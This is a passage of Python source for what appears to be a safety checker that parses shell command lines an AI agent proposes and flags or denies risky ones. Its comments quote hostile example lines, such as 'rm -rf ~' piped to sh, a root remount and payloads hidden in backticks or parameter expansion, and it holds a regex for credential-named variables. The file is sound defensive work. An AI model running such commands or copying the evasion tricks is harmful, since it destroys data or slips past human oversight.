            out.append(t)  # it may also hold something unknown: the word itself, as a variable nobody knows
        return out
    return [t]


#: A whole word that is one expansion other than $HOME / $PWD (``$X``, ``${X}``, ``${A[0]}``) or a command
#: substitution, alone or followed by ``/`` or ``/*``: whatever it holds, and the root if it holds nothing.
#: ``${X:?msg}`` is left out: it stops the script when X is unset, the guard shellcheck recommends before ``/*``.
_BARE_EXPANSION = re.compile(
    r"^(?:\$\{(?!(?:HOME|PWD)\})(?!\w+:?\?)[^}]*\}|\$(?!(?:HOME|PWD)\b)\w+|\$\(.*|`.*)(?:/\*?)?$"
)
#: A variable named for a credential: a whole word of its name (``GITHUB_TOKEN``, ``AWS_SECRET_ACCESS_KEY``, ``KEY_ID``)
#: or a name that ends in one of the long words (``PGPASSWORD``, ``GITHUBTOKEN``, ``AWSSECRETKEY``), not a substring
#: (``MONKEY``, ``TOKENIZER``).
_SECRET_VAR = re.compile(
    r"(?i)(?:^|_)(?:API_?KEYS?|KEYS?|SECRETS?|TOKENS?|PASSWORD|PASSWD|CREDENTIALS?)(?:_|$)"
    r"|(?:PASSWORD|PASSWD|PASSPHRASE|SECRET|TOKEN|APIKEY|SECRETKEY|ACCESSKEY|PRIVATEKEY|CREDENTIALS?)$"
)
_VAR_REF = re.compile(r"\$(?:\{(\w+)[^}]*\}|(\w+))")
_ENV_READ = re.compile(r"environ|process\.env|\bENV\b|getenv")
_INTERPRETER_CODE_FLAG = re.compile(r"^-[A-Za-z]*[ceEpr]$")
#: A ``mount -t`` type list as written, with nothing the shell expands (``ext4${IFS}/dev/sdb1``, ``{a,b}``, ``*``).
_MOUNT_TYPES = re.compile(r"[A-Za-z0-9_.,-]+")
#: What the shell expands in a word: a ``findmnt`` argument with one may become ``-F FILE``.
_EXPANDS = frozenset("$`{}*?[")


def _git_sub(argv: list[str]) -> tuple[str, list[str]]:
    """``(subcommand, arguments)`` of a ``git`` command line, past git's own options (``git -C dir reset --hard``)."""
    if not argv or os.path.basename(argv[0]) != "git":
        return "", []
    i = 1
    while i < len(argv):
        if argv[i] in _GIT_VALUE_OPTS:
            i += 2
        elif argv[i].startswith("-"):
            i += 1
        else:
            return argv[i], argv[i + 1 :]
    return "", []


def _mount_lists(args: list[str]) -> bool:
    """``mount`` with ``args`` only prints the mounted file systems: no operand and no option but ``-l`` (labels too)
    and ``-t TYPE`` (only that type). Anything else (a device, a directory, ``-o remount``, ``--bind``, ``-a``)
    mounts."""
    i = 0
    while i < len(args):
        if args[i] == "-l":
            i += 1
        elif (
            args[i] == "-t"
            and i + 1 < len(args)
            and not args[i + 1].startswith("-")
            and _MOUNT_TYPES.fullmatch(args[i + 1])
        ):
            i += 2
        else:
            return False
    return True


def _human_sub(argv: list[str], known: dict[str, tuple[str, ...]]) -> str | None:
    """Why a person must confirm the simple command ``argv`` (see :func:`human_check`), or None."""
    if not argv:
        return None
    name = os.path.basename(argv[0])
    sub, args = _git_sub(argv)
    if sub == "push":
        for a in args:
            long_force = a.split("=", 1)[0] in ("--force", "--force-with-lease", "--force-if-includes")
            short = a[1:] if a.startswith("-") and not a.startswith("--") else ""
            if long_force or "f" in short or (not a.startswith("-") and a.startswith("+")):
                return "Force-pushes, which can overwrite the remote history"
    elif sub == "reset" and "--hard" in args:
        return "git reset --hard discards uncommitted changes"
    elif sub == "clean":
        force = any(a == "--force" or (a.startswith("-") and not a.startswith("--") and "f" in a) for a in args)
        dry = any(a == "--dry-run" or (a.startswith("-") and not a.startswith("--") and "n" in a) for a in args)
        if force and not dry:
            return "git clean -f deletes untracked files for good"
    elif name == "rm":
        flags = [t for t in argv[1:] if t.startswith("-") and t != "--"]
        if any(t == "--recursive" or (not t.startswith("--") and ("r" in t or "R" in t)) for t in flags):
            for t in (t for t in argv[1:] if not t.startswith("-")):
                # `$X/build` names a place inside; a bare `$X` or `$(cmd)` can be anything
                if any(_BARE_EXPANSION.match(r) for r in _resolve_target(t, known)):
                    return "rm -r on a path the command line does not show"
    elif name in ("echo", "printf", "print"):
        for a in argv[1:]:
            for m in _VAR_REF.finditer(a):
                if _SECRET_VAR.search(m.group(1) or m.group(2) or ""):
                    return "Prints a variable that holds a credential"
    elif name in ("mount", "umount") or name.startswith(("mount.", "umount.")):
        # `mount -o remount,rw /`, `mount --bind / dir`: a user's `mount *` allow was meant for the listing
        if name != "mount" or not _mount_lists(argv[1:]):
            return "Mounts or unmounts a file system"
    elif name == "findmnt":
        from .engine import _READONLY_OPTS, _opts_ok  # engine imports this module

        # `-F FILE` reads the file; a user's `findmnt *` and an expanding `-t` value must not reach it
        if not _opts_ok(_READONLY_OPTS["findmnt"], argv[1:]) or any(_EXPANDS & set(a) for a in argv[1:]):
            return "findmnt may read a file the command line does not show"
    elif _is_interpreter(name) and name not in _SHELLS and name not in ("source", ".", "eval"):
        for flag, code in zip(argv[1:], argv[2:], strict=False):
            if _INTERPRETER_CODE_FLAG.match(flag) and _ENV_READ.search(code):
                return "Reads the whole environment, which holds credentials"
    return None


def _human_parsed(parsed: Parsed, known: dict[str, tuple[str, ...]], cond: frozenset[str] = frozenset()) -> str | None:
    cond = cond | _conditional_names(parsed.clean)
    need = {k for ks in parsed.child_subs for k in ks}
    at: dict[int, dict[str, tuple[str, ...]]] = {}  # the variables at each sub a child came from
    for k, sub in enumerate(parsed.subs):
        if k in need:
            at[k] = dict(known)
        tokens = _tokens(sub)
        argv = _command_argv(tokens)
        spelled = _resolve_echo(sub)  # `rm -rf $(echo build)` deletes `build`: read the line as it runs
        hit = _human_sub(argv if spelled == sub else _command_argv(_tokens(spelled)), known)
        if hit:
            return hit
        _note_vars(known, tokens, argv, cond)
    for child, ks in zip(parsed.children, parsed.child_subs, strict=True):
        seen = [at[k] for k in ks if k in at]  # a substitution runs where it sits, not where the line ends
        hit = _human_parsed(child, _merge_known(seen) if seen else dict(known), cond)
        if hit:
            return hit
    return None


def human_check(parsed: Parsed) -> str | None:
    """Why a person must confirm the command line even though no rule forbids it, or None: force pushes, ``git reset
    --hard``, ``git clean -f``, a recursive delete of a path only a variable names, printing a credential variable, an
    interpreter dumping the whole environment and a ``mount``/``umount`` that is no listing. Not hardlines (a
    legitimate task does these), but nobody is asked on the model's behalf: auto mode stops and asks, an unattended run
    is refused; yolo, which asks nothing, is not consulted. ``parsed`` is the parse :func:`check_parse` returned."""
    if parsed.expansion_over_cap:
        return f"A brace expansion gives more than {_BRACE_MAX_WORDS} words, too many to check"
    try:
        return _human_parsed(parsed, {}) or next(
            (why for alt in parsed.expanded if (why := _human_parsed(alt, {}))), None
        )
    except _TooDeep:
        return None  # check_parse refused such a line before this ran


@dataclass
class Heredoc:
    """A heredoc fed to a command. Its body is data when the delimiter is quoted; an unquoted body is expanded by the
    shell, so the ``$(...)`` and backtick ``payloads`` in it run."""

    body: str
    quoted: bool
    payloads: list[str] = field(default_factory=list)


@dataclass
class Parsed:
    """A shell command line taken apart: the top-level simple commands and everything nested inside them."""

    subs: list[str] = field(default_factory=list)  # split on && || ; | & |& newline ( ), quote-aware
    nested: list[str] = field(default_factory=list)  # inside $(...), `...`, <(...), sh -c "...", eval, ssh (flat)
    #: an open quote, $(, <( or backtick at the end: what the shell does with the rest is not what we parsed
    unterminated: bool = False
    #: a comment that contains a quote character (an old trick to hide the next line inside a "quote")
    comment_quote: bool = False
    #: a comment with a quote character that ends the text (``npm test  # don't watch``): nothing follows it to hide,
    #: so it does not count as comment_quote at the top level (see _scan; a nested payload's still counts, see parse)
    tail_comment_quote: bool = False
    pipelines: list[list[str]] = field(default_factory=list)  # the subs grouped by | and |&
    #: per sub: the operators between it and the sub before it (``&&``, ``;``, ``(``, ``|`` ..., run together); one
    #: more entry for those after the last sub
    seps: list[str] = field(default_factory=list)
    clean: str = ""  # the line without comments, line continuations and heredoc bodies (what the regexes see)
    #: $(...)/`...`/<(...) payloads per sub, those of its unquoted heredoc bodies included
    sub_payloads: list[list[str]] = field(default_factory=list)
    heredocs: list[list[Heredoc]] = field(default_factory=list)  # per sub: the heredocs fed to it
    #: per sub: "shell" or "other" when an interpreter runs a heredoc fed to it as its program, the sub itself
    #: (``bash <<EOF``) or a later stage of its pipeline (``cat <<EOF | sh``); "" otherwise
    code_heredoc: list[str] = field(default_factory=list)
    #: per sub: the ``ssh host`` stages of its pipeline that run a heredoc fed to it as a script on that host
    remote_heredoc: list[list[str]] = field(default_factory=list)
    open_heredoc: bool = False  # a heredoc with no line after it to start its body
    open_bracket: bool = False  # a ${, [, a=( ... still open at the end (see _scan)
    #: nested deeper than the parser follows (_SCAN_MAX_DEPTH, parse): what runs in there was never read as commands
    too_deep: bool = False
    children: list[Parsed] = field(default_factory=list)  # the parsed payloads
    #: per child: the indices of the subs it came from (a payload of theirs, the heredoc fed to one): the child runs in
    #: the directories that sub may run in (see _check_parsed)
    child_subs: list[list[int]] = field(default_factory=list)
    #: set by check_parse: the line and its nested commands parsed again brace-expanded and ``$IFS``-split (see
    #: _expanded_text), for the checks that read the parse; and whether an expansion was too large to check
    expanded: list[Parsed] = field(default_factory=list)
    expansion_over_cap: bool = False


_LINE_END = re.compile(r"[ \t]*(?:\n|$)")

#: a cap on the total characters ``_match_paren`` scans in one top-level ``parse`` (shared by every nested scan, so
#: substitutions, quotes and arithmetic cannot multiply it); past it an open ``(`` is left unresolved (the command is
#: unterminated) instead of rescanning quadratically, and ``check`` denies the command (``scan-budget``)
_SCAN_BUDGET = 100_000

#: how deep ``_scan`` follows nested ``$(...)``/backticks before it stops and marks the command unterminated and too
#: deep (``check`` denies it: ``scan-depth``). Real commands nest a handful deep; a long run of substitutions bash
#: never closes is what reaches this (``parse`` stops at _PARSE_MAX_DEPTH, so deeper payloads are denied anyway).
_SCAN_MAX_DEPTH = 24

#: how many levels of nested commands ``parse`` reads (``$(...)``, ``bash -c``, ``eval``, a heredoc a shell runs ...);
#: a command with more than that is too deep and ``check`` denies it (``scan-depth``)
_PARSE_MAX_DEPTH = 6


def _match_paren(text: str, open_idx: int, arith: bool | None = None, budget: list[int] | None = None) -> int:
    """Index of the ``)`` that closes the ``(`` at ``open_idx`` (quote, escape, comment and heredoc aware); -1 when
    unbalanced. In arithmetic (``arith``; by default when the text there is ``((``) a ``<<`` is a shift and a ``#``
    starts no comment."""
    depth, i, n = 0, open_idx, len(text)
    heredocs: list[HeredocWord] = []
    if arith is None:
        arith = text.startswith("((", open_idx)  # $((...)): a << in it is a shift
    while i < n:
        if budget is not None and budget[0] < 0:
            return -2  # scanned too far already: the caller treats the ((...)) as unresolved
        start = i
        if text[i] == "\\":
            i += 2
        elif text[i] == "'":
            j = text.find("'", i + 1)
            if j < 0:
                return -1
            i = j + 1
        elif text[i] == '"':
            i += 1
            while i < n and text[i] != '"':
                i += 2 if text[i] == "\\" else 1
            if i >= n:
                return -1
            i += 1
        elif text.startswith("<<<", i):
            i += 3
        elif text.startswith("<<", i) and not arith:
            i, heredoc = _heredoc_word(text, i)
            if heredoc is None:
                return -1  # where the body ends is unknown
            heredocs.append(heredoc)
        elif text[i] == "\n" and heredocs:
            i = _skip_heredoc_bodies(text, i + 1, heredocs)
        elif text[i] == "#" and not arith and i > open_idx and text[i - 1] in " \t\n;&|()<>":
            eol = text.find("\n", i)
            i = n if eol < 0 else eol
        else:
            if text[i] == "(":
                depth += 1
            elif text[i] == ")":
                depth -= 1
                if depth == 0:
                    return i
            i += 1
        if budget is not None:
            budget[0] -= (i - start) or 1  # charge the characters scanned, quote/comment/heredoc jumps included
    return -1


def _arith_end(text: str, i: int, budget: list[int] | None = None) -> int:
    """Index of the last ``)`` of the arithmetic command ``((...))`` at ``i``, where ``<<`` is a shift, or -1 when it
    is not one: as in bash, the inner ``(`` must close right before a ``)`` (``((a) )`` is two subshells)."""
    inner = _match_paren(text, i + 1, arith=True, budget=budget)
    if inner == -2:
        return -2
    return inner + 1 if inner > 0 and text.startswith(")", inner + 1) else -1


def _scan(text: str, budget: list[int] | None = None, _depth: int = 0) -> Parsed:
    """Quote-aware split into simple commands and pipelines, plus the payloads of the substitutions found on the way.
    ``#`` starts a comment only at the start of a word outside quotes; ``\\<newline>`` joins lines; ``<<`` starts a
    heredoc only outside quotes and outside an open ``((...))``, ``${...}``, ``$[...]``, ``[...]`` or ``a=(...)``,
    however far back it opened (its body is not commands; the substitutions in an unquoted body are payloads of the
    command it is fed to). In ``((...))`` a ``<<`` is a shift; one that bash may not read as a heredoc, or whose body
    end bash may see elsewhere (in the other brackets, an odd delimiter word), makes the command unterminated and the
    next lines stay commands."""
    out = Parsed()
    if _depth > _SCAN_MAX_DEPTH:
        # too deeply nested to resolve: stop here rather than recurse further. What runs in there is unknown, so the
        # command is too deep (check denies it), and open_bracket makes the enclosing substitution unsure.
        out.unterminated = out.open_bracket = out.too_deep = True
        out.clean = text
        return out
    cur: list[str] = []
    cur_payloads: list[str] = []
    clean: list[str] = []
    pipe: list[str] = []
    heredocs: list[HeredocWord] = []  # the heredocs started on this line
    heredoc_info: list[tuple[bool, int]] = []  # per delimiter: quoted, index of the sub it is fed to
    # the open brackets, innermost last: "((" (with the index of its last ")"), "${", "{" (inside "${"), "[" (also for
    # "$["), "=(" and "=(!" (an a=(...) with an operator in it), "$(" (a substitution whose payload ends in an open
    # bracket); the last two never close. A closer that does not match the innermost is ignored, so an unsure bracket
    # stays open: a << then needs a person instead of hiding the next lines
    ctx: list[tuple[str, int]] = []
    i, n = 0, len(text)
    if budget is None:
        budget = [_SCAN_BUDGET]  # top-level call: one budget shared with every nested scan below

    def emit(s: str) -> None:
        cur.append(s)
        clean.append(s)

    seps: list[str] = []  # the operators since the last sub (Parsed.seps)

    def flush(sep: str, piped: bool = False) -> None:
        nonlocal pipe
        part = "".join(cur).strip()
        if part:
            out.seps.append("".join(seps))
            seps.clear()
            out.subs.append(part)
            out.sub_payloads.append(list(cur_payloads))
            out.heredocs.append([])
            pipe.append(part)
        elif piped and not pipe and out.pipelines:
            pipe = out.pipelines.pop()  # `(a) | b`: the subshell feeds b
        cur.clear()
        cur_payloads.clear()
        if not piped and pipe:
            out.pipelines.append(pipe)
            pipe = []
        clean.append(sep)
        seps.append(sep)

    def subst(at: int, open_len: int) -> tuple[int, str]:
        """``$(``, ``<(`` or ``>(`` at ``at``: (index after the closing paren, cleaned text)."""
        end = _match_paren(text, at + open_len - 1, budget=budget)
        if end < 0:  # unbalanced, or past the scan budget: the substitution is unterminated
            out.unterminated = True
            end = n
        payload = _subst_payload(text, at, end)
        cur_payloads.append(payload)
        inner = _scan(payload, budget, _depth + 1)
        out.too_deep = out.too_deep or inner.too_deep
        # `$(cat <<EOF)`: bash reads the body from the lines after the substitution
        out.unterminated = out.unterminated or inner.open_heredoc
        if inner.open_bracket:
            # `$(a[)...`: bash reads on past a ) in a bracket, so where the substitution ends is unsure
            out.unterminated = True
            ctx.append(("$(", -1))
        return end + 1, text[at : at + open_len] + inner.clean.strip() + ")"

    def backtick(at: int, dquoted: bool = False) -> tuple[int, str]:
        """`` ` `` at ``at``: (index after the closing backtick, cleaned text). bash runs the payload unescaped."""
        end = _backtick_end(text, at)
        if end < 0:
            out.unterminated = True
            end = n
        payload = _unescape_backticks(text[at + 1 : end], dquoted)
        # the text up to the next backtick, escaped or not, is read too, as before the unescaping, and the scan goes on
        # from there (an earlier or equal point than ``end``): it holds no backtick, so it adds one flat scan per
        # backtick and no nesting, and the text after it is still read as commands
        first = text.find("`", at + 1)
        upto_next = text[at + 1 : n if first < 0 else first]
        for p in dict.fromkeys([payload, upto_next]):
            cur_payloads.append(p)
            # the scan goes on inside and after the backtick, so a payload is read twice (and again at every level
            # of nesting): its characters are charged to the budget, and past it the command is denied (check)
            budget[0] -= len(p) or 1
            if budget[0] < 0:
                break
            inner_bt = _scan(p, budget, _depth + 1)
            out.too_deep = out.too_deep or inner_bt.too_deep
            out.unterminated = out.unterminated or inner_bt.open_heredoc or inner_bt.open_bracket
        end = n if first < 0 else min(end, first)
        return end + 1, text[at : end + 1]

    while i < n:
        while ctx and ctx[-1][0] == "((" and i > ctx[-1][1]:
            ctx.pop()  # past the )) of an arithmetic command
        c = text[i]
        if ctx and ctx[-1][0] == "=(" and (c in ";|&" or (c in "<>" and text[i + 1 : i + 2] != "(")):
            ctx[-1] = ("=(!", -1)  # an operator in a=(...): bash drops the rest of the line, heredocs included
        if c == "\\" and i + 1 < n:
            if text[i + 1] != "\n":  # \<newline> is a line continuation: both go
                emit(text[i : i + 2])
            i += 2
        elif c == "'":
            j = text.find("'", i + 1)
            if j < 0:
                out.unterminated = True
                j = n - 1
            emit(text[i : j + 1])
            i = j + 1
        elif c == '"':
            piece, j, closed = ['"'], i + 1, False
            while j < n:
                d = text[j]
                if d == '"':
                    closed, j = True, j + 1
                    break
                if d == "\\" and j + 1 < n:
                    if text[j + 1] != "\n":
                        piece.append(text[j : j + 2])
                    j += 2
                elif text.startswith("$(", j):
                    j, s = subst(j, 2)
                    piece.append(s)
                elif d == "`":
                    j, s = backtick(j, dquoted=True)
                    piece.append(s)
                else:
                    piece.append(d)
                    j += 1
            if closed:
                piece.append('"')
            else:
                out.unterminated = True
            emit("".join(piece))
            i = j
        elif c == "#" and (not cur or (len(cur[-1]) == 1 and cur[-1] in " \t<>&")):
            eol = text.find("\n", i)
            eol = n if eol < 0 else eol
            if any(q in text[i:eol] for q in "'\"`"):
                # A quote only hides something when text follows the comment: a shell that did not take the `#` as
                # a comment would read the quote as opening a string that swallows the next lines. In a comment that
                # ends the text (no open bracket either) it would only open a string that never closes: a syntax
                # error, and the shell runs nothing of that line. Such a comment is recorded apart, and parse()
                # counts it only where the text goes on after it (a $(...) payload, a `bash -c` string).
                if text[eol:].strip() or ctx:
                    out.comment_quote = True
                else:
                    out.tail_comment_quote = True
            i = eol
        elif text.startswith(("$(", "<(", ">("), i):
            i, s = subst(i, 2)
            emit(s)
        elif text.startswith(("${", "$["), i):
            ctx.append(("${" if text[i + 1] == "{" else "[", -1))
            emit(text[i : i + 2])
            i += 2
        elif c in "[]{}":
            top = ctx[-1][0] if ctx else ""
            if c == "[" or (c == "{" and top in ("${", "{")):  # a bare { opens nothing outside ${...}
                ctx.append((c, -1))
            elif (c == "]" and top == "[") or (c == "}" and top in ("${", "{")):
                ctx.pop()
            emit(c)
            i += 1
        elif c == "`":
            i, s = backtick(i)
            emit(s)
        elif text.startswith("<<<", i):
            emit("<<<")
            i += 3
        elif text.startswith("<<", i) and ctx:
            # in ((...)) a shift; in the other brackets bash reads no heredoc either (or fails on the line), but where
            # its word or line ends is unsure, and so is a shift at the end of a line (a heredoc with no word outside)
            if any(kind != "((" for kind, _ in ctx) or _LINE_END.match(text, i + 2):
                out.unterminated = True
            emit("<<")
            i += 2
        elif text.startswith("<<", i):
            end, heredoc = _heredoc_word(text, i)
            if heredoc:
                heredocs.append(heredoc)
                heredoc_info.append((heredoc[2], len(out.subs)))  # the sub being built gets this index
                emit(text[i:end])
                i = end
            else:
                out.unterminated = True
                emit("<<")
                i += 2
        elif c == "\n":
            flush("\n")
            if heredocs and ctx:
                # `cat <<EOF ${x:-<newline>...}`: bash reads the body after the line the bracket closes on; the next
                # lines stay commands
                out.unterminated = True
                heredocs.clear()
                heredoc_info.clear()
            bodies: list[str] = []
            i = _skip_heredoc_bodies(text, i + 1, heredocs, bodies)
            for (quoted, k), body in zip(heredoc_info, bodies, strict=True):
                payloads, open_ = ([], False) if quoted else _body_payloads(body, budget)
                out.heredocs[k].append(Heredoc(body, quoted, payloads))
                out.sub_payloads[k].extend(payloads)
                out.unterminated = out.unterminated or open_
            heredoc_info.clear()
        elif text[i : i + 2] in ("&&", "||"):
            flush(text[i : i + 2])
            i += 2
        elif text[i : i + 2] == "|&":
            flush("|&", piped=True)
            i += 2
        elif c == "|" and i and text[i - 1] == ">" and (i - 1 - len(text[: i - 1].rstrip("\\"))) % 2 == 0:
            if i > 1 and text[i - 2] in "<>&":
                # `&>|`, `>>|`, `<>|`: dash reads `&>|f` as `&` then `>|f` (truncate f, background the command), bash
                # fails on the line; split it as a pipe and let no rule vouch for it
                out.unterminated = True
                flush("|", piped=True)
            else:
                emit(c)  # `>|f` (`>` past noclobber) is a redirection, not a pipe; `\>|sh` is a literal > piped to sh
            i += 1
        elif c == "|":
            flush("|", piped=True)
            i += 1
        elif c == ";":
            flush(";")
            i += 1
        elif c == "&":
            prev = text[i - 1] if i else ""
            nxt = text[i + 1] if i + 1 < n else ""
            if prev in "<>" or nxt == ">":  # 2>&1, >&2, &>file: part of a redirection
                emit(c)
            else:
                flush("&")  # a lone & backgrounds the command; what follows is another command
            i += 1
        elif c in "()":
            top = ctx[-1][0] if ctx else ""
            if c == "(":
                if top == "=(":
                    ctx[-1] = ("=(!", -1)
                elif cur and cur[-1] == "=":
                    ctx.append(("=(", -1))  # a=(...), also a=((...)): no arithmetic
                elif top != "((" and text.startswith("((", i):
                    end = _arith_end(text, i, budget)
                    if end == -2:  # too long to resolve: an open (( that never closes, so the command is unterminated
                        out.unterminated = True
                        ctx.append(("((", n))
                    elif end > 0:
                        ctx.append(("((", end))
            elif top == "=(":
                ctx.pop()
            flush(c)
            i += 1
        else:
            emit(c)
            i += 1
    flush("")
    out.seps.append("".join(seps))
    out.open_heredoc = bool(heredocs)
    out.open_bracket = any(kind != "((" or end >= n for kind, end in ctx)
    out.clean = "".join(clean)
    try:
        out.code_heredoc, out.remote_heredoc = _code_heredocs(out)
    except _TooDeep:  # a stage that alternates wrappers and reserved words endlessly (see _command_argv)
        out.code_heredoc, out.remote_heredoc = [""] * len(out.subs), [[] for _ in out.subs]
        out.too_deep = True
    return out


_REDIRECT_WORD = re.compile(r"(?:\d*|&)(?:<<?<?|>>?|<>|[<>]&)")


def _without_redirects(words: list[str]) -> list[str]:
    """``words`` without the redirections (``<<EOF``, ``2>&1``, ``> out``, ``<<< text``): a redirect is not the script
    operand of ``bash <<EOF``."""
    out: list[str] = []
    skip = False
    for word in words:
        if skip:
            skip = False
            continue
        m = _REDIRECT_WORD.match(word)
        if m:
            skip = m.end() == len(word)  # a lone operator takes the next word as its target
        else:
            out.append(word)
    return out


def _ssh_command(args: list[str]) -> list[str]:
    """The remote command of ``ssh`` with arguments ``args`` ([] when there is none). Like ssh: options also after the
    host name, ``--`` ends them."""
    host, i = False, 0
    while i < len(args):
        a = args[i]
        i += 1
        if a == "--":
            return args[i:] if host else args[i + 1 :]
        if a.startswith("-") and len(a) > 1:
            for k, ch in enumerate(a[1:], 1):
                if ch in SSH_VALUE_OPTS["ssh"]:
                    i += 0 if a[k + 1 :] else 1
                    break
        elif host:
            return args[i - 1 :]
        else:
            host = True
    return []


def _stdin_program(stage: str) -> str:
    """ "shell" or "other" when ``stage`` is an interpreter that executes its stdin as a program (``bash``,
    ``python3 -``, ``sudo sh -s``, ``ssh host`` with no command: the remote login shell), else ""."""
    argv = _command_argv(_without_redirects(_tokens(stage)))
    if argv[:1] == ["ssh"]:
        remote = _ssh_command(argv[1:])
        return _stdin_program(" ".join(remote)) if remote else "shell"
    if not (argv and _is_interpreter(argv[0]) and _runs_stdin_as_code(argv)):
        return ""
    return "shell" if argv[0] in _SHELLS or argv[0] in ("source", ".") else "other"


def _code_heredocs(parsed: Parsed) -> tuple[list[str], list[list[str]]]:
    """Per sub: what runs a heredoc fed to it as a program, the sub itself or a later stage of its pipeline, and the
    ssh stages among them (see Parsed.code_heredoc, Parsed.remote_heredoc)."""
    out = [""] * len(parsed.subs)
    remote: list[list[str]] = [[] for _ in parsed.subs]
    if not any(parsed.heredocs):
        return out, remote
    base = 0  # the pipelines list the subs in order
    for stages in parsed.pipelines:
        runs = [_stdin_program(s) for s in stages]
        argvs = [_command_argv(_without_redirects(_tokens(s))) for s in stages]
        ssh = [shlex.join(a) if a[:1] == ["ssh"] and r == "shell" else "" for a, r in zip(argvs, runs, strict=True)]
        for k in range(len(stages)):
            if parsed.heredocs[base + k]:
                out[base + k] = "shell" if "shell" in runs[k:] else next((r for r in runs[k:] if r), "")
                remote[base + k] = [s for s in ssh[k:] if s]
        base += len(stages)
    return out, remote


def _trap_actions(args: list[str]) -> list[str]:
    """The action strings of ``trap`` with arguments ``args``: shell that runs later (at exit, on a signal, on
    ERR/DEBUG), so each is read like a ``bash -c`` payload. The shells disagree on what an option is: bash takes
    ``-l``/``-p``/``-P`` and fails on any other ``-x``, dash and ash fail on any ``-x``, and a ``+x`` word is the action
    in all three; zsh reads every first word but ``--`` as the action. Both readings are returned (reading one too
    many is safe). Nothing for ``trap -l``/``-p`` in bash, a lone ``-`` (resets the traps) or an empty action."""
    out: list[str] = []
    i = 0
    while i < len(args) and len(args[i]) > 1 and args[i].startswith("-") and args[i] != "--":
        i += 1
    letters = "".join(a[1:] for a in args[:i])
    if i < len(args) and args[i] == "--":
        i += 1
    if not set(letters) & set("lp") and i < len(args):
        out.append(args[i])
    first = args[1:] if args[:1] == ["--"] else args
    if first:
        out.append(first[0])
    return [a for a in dict.fromkeys(out) if a not in ("", "-")]


#: Shell options that take the next word as their value (``bash -o pipefail -c ...``, ``--rcfile FILE``).
_SHELL_VALUE_OPTS = frozenset({"-o", "+o", "-O", "+O", "--rcfile", "--init-file"})


def _shell_c_code(argv: list[str]) -> list[str]:
    """The command string of a shell run with ``-c`` (``sh -c CMD``, ``bash -lc CMD``, ``bash -o pipefail -c CMD``):
    the first word after the options, when an option cluster has a ``c``; else nothing. A cluster ending in ``o``/``O``
    takes the next word as its value (``bash -euo pipefail -c CMD``); fish also takes ``--command CMD`` (any prefix of
    it down to ``--c``, as its getopt does) and ``--command=CMD``."""
    code, i = False, 1
    while i < len(argv) and argv[i][:1] in ("-", "+") and len(argv[i]) > 1:
        a = argv[i]
        if a == "--":
            i += 1
            break
        key, eq, value = a.partition("=")
        if argv[0] == "fish" and len(key) >= 3 and "--command".startswith(key):
            return [value] if eq else argv[i + 1 : i + 2]
        code = code or (a[0] == "-" and not a.startswith("--") and "c" in a[1:])
        i += 2 if a in _SHELL_VALUE_OPTS or (not a.startswith("--") and a[-1] in "oO") else 1
    return [argv[i]] if code and i < len(argv) else []


def _launcher_payloads(sub: str) -> list[str]:
    """Quoted arguments of ``bash -c``, ``ssh host "..."``, ``sudo sh -c ...``, the joined arguments of ``eval``, the
    action string of ``trap`` (see _trap_action), the values of ``ssh -oProxyCommand=...`` (see ssh_option_commands) and
    the command line of ``wsl.exe``, ``cmd.exe /c`` and ``powershell.exe -Command`` (see _windows_command_line):
    strings run as commands, unquoted as the shell unquotes them (see _shell_words). An unquoted ``${...}`` is read
    both as written and as the text its word gives (``bash -c ${x:+'`a`'}`` runs `` `a` ``), a ``${...}`` in double
    quotes both as written and with the backslashes the shell drops there removed (``bash -c "${x:+\\`a\\`}"`` runs
    `` `a` ``), every combination of the two, and shlex's reading is checked as well. Identical readings are one
    reading."""
    out: list[str] = []
    # the readings differ only in a ${...} unit: without one they are all the first, read once (a line of thousands of
    # simple commands is read once per command, see engine._secret_access)
    flags = [(u, e) for u in (False, True) for e in (True, False)] if "${" in sub else [(False, True)]
    readings = [tuple(_shell_words(sub, unquote, unescape)) for unquote, unescape in flags]
    for toks in dict.fromkeys([*readings, tuple(_tokens(sub))]):  # shlex's reading too, as before _shell_words
        pre = _strip_wrappers(_past_reserved(list(toks)))
        if len(pre) > 1 and os.path.basename(pre[0]) == "eval":
            out.append(" ".join(pre[1:]))
        real = _command_argv(list(toks))
        if real and _is_launcher_name(real[0]):
            out += [t for t in real[1:] if not t.startswith("-") and re.search(r"\s|[;&|$`<>()]", t)]
        if real and (real[0] in _SHELLS or real[0] == "ash"):
            out += _shell_c_code(real)  # `bash -c env`: one word with nothing to split is code all the same
        if real and real[0] == "trap":
            out += _trap_actions(real[1:])
        out += _launch_code(real)  # flock -c, script -c, tmux new ..., sg, runuser -c (see _launch_code)
        if real:
            out += ssh_option_commands(real[0], real[1:])
            out += exec_option_commands(list(toks))  # git -c core.pager=..., man -P ... (see exec_option_commands)
            out += _windows_command_line(real[0], real[1:])
        out += exec_env_commands(list(toks))  # GIT_PAGER='...' git log, EDITOR=... crontab -e (see exec_env_commands)
    return list(dict.fromkeys(out))


def parse(command: str, _depth: int = 0, budget: list[int] | None = None) -> Parsed:
    """Split ``command`` into simple commands and collect every command nested inside it (recursively)."""
    if budget is None:
        budget = [_SCAN_BUDGET]  # one budget for the whole command, so nesting cannot multiply the paren scan
    parsed = _scan(command, budget)
    if budget[0] < 0 or parsed.too_deep:
        return parsed  # the parser gave up and check() denies the command: its nested commands are not read
    # each payload, read once, and the subs it came from (Parsed.child_subs), in the order they appear
    payloads: dict[str, list[int]] = {}
    for k, ps in enumerate(parsed.sub_payloads):
        for p in ps:
            payloads.setdefault(p, []).append(k)
    try:
        for k, sub in enumerate(parsed.subs):
            for p in _launcher_payloads(sub):
                payloads.setdefault(p, []).append(k)
        for j, stages in enumerate(parsed.pipelines):
            if j and stages[0].strip() in ("}", ")"):  # { echo 'rm -rf ~'; } | at now: the group's last command
                stages = parsed.pipelines[j - 1][-1:] + stages[1:]
            for p, stage in _piped_text_code(stages):  # echo 'rm -rf ~' | sh
                payloads.setdefault(p, []).append(parsed.subs.index(stage) if stage in parsed.subs else 0)
    except _TooDeep:  # see _command_argv
        parsed.too_deep = True
        return parsed
    if _depth >= _PARSE_MAX_DEPTH:
        # pathological nesting is cut off: commands nested in here are never read, so the command is too deep
        parsed.too_deep = bool(payloads) or "shell" in parsed.code_heredoc
        return parsed
    # a unit is read in more than one way (see _scan, _body_payloads, _launcher_payloads), and each reading is a subtree
    # of its own, so the work would multiply with every level of nesting. An identical reading is parsed once, and the
    # characters of every reading but the first are charged to the shared budget: past it the command is denied
    # (``scan-budget``) instead of read twice over
    for n, (payload, origin) in enumerate(payloads.items()):
        if n:
            budget[0] -= len(payload) or 1
